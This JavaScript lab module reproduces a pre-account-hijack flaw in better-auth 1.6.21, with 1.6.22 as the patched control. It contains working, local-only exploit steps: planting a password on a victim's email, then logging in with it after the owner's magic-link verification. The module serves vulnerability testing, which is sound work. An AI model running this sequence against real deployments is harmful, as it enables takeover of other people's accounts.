// Reference lab on the REAL package: better-auth with email+password sign-up (open registration,
// requireEmailVerification: true) and the magic-link plugin, on the in-memory adapter.
// The attacker registers the victim's address with a password of their choosing; the account is
// unverified, so that password is refused. Later the real owner signs in with a magic link, which
// marks the account verified. Vulnerable: better-auth 1.6.21, which keeps the password set before
// anyone proved control of the mailbox, so the attacker's password now opens the victim's account
// (GHSA-qq9h-g4jm-xgf3, no CVE). Patched: better-auth 1.6.22.
// The victim's mailbox is lab-internal: sendMagicLink stores the link, and verify() opens it the way
// the owner would, over HTTP.
import { createRequire } from 'node:module';
import { client, serve } from './_kit.mjs';

export const meta = { playbook: 'pre-account-hijack-email-link' };
const require = createRequire(import.meta.url);

export async function start({ patched }) {
  const v = patched ? 'better-auth-1.6.22' : 'better-auth-1.6.21';
  const { betterAuth } = await import(require.resolve(v));
  const { memoryAdapter } = await import(require.resolve(`${v}/adapters/memory`));
  const { magicLink } = await import(require.resolve(`${v}/plugins/magic-link`));
  const mailbox = [];
  let auth;
  const srv = await serve(async (req, res, url, raw) => {
    const r = await auth.handler(
      new Request(`${base}${req.url}`, { method: req.method, headers: req.headers, body: raw || undefined, redirect: 'manual' }),
    );
    const headers = Object.fromEntries([...r.headers].filter(([k]) => k !== 'set-cookie'));
    const cookies = r.headers.getSetCookie();
    if (cookies.length) headers['set-cookie'] = cookies;
    res.writeHead(r.status, headers);
    res.end(Buffer.from(await r.arrayBuffer()));
  });
  const base = srv.url;
  auth = betterAuth({
    baseURL: base,
    secret: 'loid-reference-lab-secret-0123456789abcdef',
    database: memoryAdapter({ user: [], session: [], account: [], verification: [] }),
    emailAndPassword: { enabled: true, requireEmailVerification: true },
    plugins: [magicLink({ sendMagicLink: async ({ email, url }) => void mailbox.push({ email, url }) })],
    logger: { disabled: true },
  });
  return { url: base, mailbox, close: () => srv.close() };
}

export async function verify(base, lab) {
  const http = client(base);
  const origin = { origin: base };
  const victim = 'dana@ridge.example';
  const planted = { email: victim, password: 'planted-pass-81c4' };
  // 1. the attacker registers the victim's address with their own password
  const signUp = await http('POST', '/api/auth/sign-up/email', { body: { ...planted, name: 'dana' }, headers: origin });
  // 2. control: the planted password is refused while the address is unverified
  const before = await http('POST', '/api/auth/sign-in/email', { body: planted, headers: origin });
  // 3. the owner signs in with a magic link delivered to their own mailbox
  const request = await http('POST', '/api/auth/sign-in/magic-link', { body: { email: victim, callbackURL: '/' }, headers: origin });
  const link = lab.mailbox.find((m) => m.email === victim)?.url;
  const click = link ? await http('GET', new URL(link).pathname + new URL(link).search, { headers: origin }) : { status: 0, headers: { get: () => null } };
  const ownerSession = /session_token=/.test(click.headers.get('set-cookie') ?? '');
  // 4. the attacker tries the planted password again
  const after = await http('POST', '/api/auth/sign-in/email', { body: planted, headers: origin });
  return {
    control: signUp.status === 200 && before.status === 403 && before.json?.code === 'EMAIL_NOT_VERIFIED' && request.status === 200 && ownerSession,
    controlEvidence: `sign-up with the victim's address ${signUp.status}, planted password before the owner signs in ${before.status} ${before.json?.code}, owner's magic link ${click.status}${ownerSession ? ' with a session' : ''}`,
    ok: after.status === 200 && after.json?.user?.email === victim && Boolean(after.json?.token),
    evidence: `planted password after the owner's magic-link sign-in → ${after.status}${after.json?.user?.email ? ` (session for ${after.json.user.email})` : ` ${after.json?.code ?? ''}`}`,
    steps: ['registration-surface', 'plant-account', 'owner-verifies', 'verify'],
  };
}
